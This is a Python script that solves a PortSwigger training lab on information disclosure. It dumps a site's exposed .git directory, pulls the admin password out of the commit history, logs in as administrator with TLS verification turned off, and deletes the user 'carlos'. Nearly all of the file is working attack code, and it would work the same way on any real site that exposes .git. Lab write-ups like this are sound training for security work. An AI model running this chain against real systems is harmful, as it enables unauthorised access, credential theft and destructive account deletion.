#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: Information disclosure in version control history.

Dumps the exposed .git directory, extracts the admin password from git history,
logs in as administrator, and deletes carlos.

Requires: pip install git-dumper
"""

import argparse
import re
import subprocess
import tempfile
import os
import requests
import urllib3

urllib3.disable_warnings()


def dump_repo(lab_url: str, dest: str) -> None:
    subprocess.run(
        ["git-dumper", f"{lab_url}/.git/", dest],
        check=True,
        capture_output=True,
    )


def extract_password(repo_dir: str) -> str:
    result = subprocess.run(
        ["git", "diff", "HEAD~1", "HEAD"],
        cwd=repo_dir,
        capture_output=True,
        text=True,
    )
    match = re.search(r'-ADMIN_PASSWORD=(\S+)', result.stdout)
    return match.group(1) if match else None


def delete_carlos(lab_host: str, password: str) -> None:
    session = requests.Session()
    session.verify = False

    resp = session.post(
        f"https://{lab_host}/login",
        data={"username": "administrator", "password": password},
        allow_redirects=True,
    )
    print(f"[*] Login response: {resp.status_code}")

    resp = session.get(f"https://{lab_host}/admin/delete?username=carlos")
    print(f"[*] Delete carlos: {resp.status_code}")
    print("[+] Done — lab solved." if resp.status_code in (200, 302) else f"[-] {resp.text[:200]}")


def main():
    parser = argparse.ArgumentParser(
        description="Recover admin password from exposed .git history and delete carlos"
    )
    parser.add_argument("lab_host", help="Lab hostname (e.g. LAB-ID.web-security-academy.net)")
    args = parser.parse_args()

    lab_url = f"https://{args.lab_host}"

    with tempfile.TemporaryDirectory() as tmp:
        print(f"[*] Dumping .git to {tmp}")
        dump_repo(lab_url, tmp)

        password = extract_password(tmp)
        if not password:
            print("[-] Could not extract password from git history.")
            return

        print(f"[+] Admin password: {password}")
        delete_carlos(args.lab_host, password)


if __name__ == "__main__":
    main()
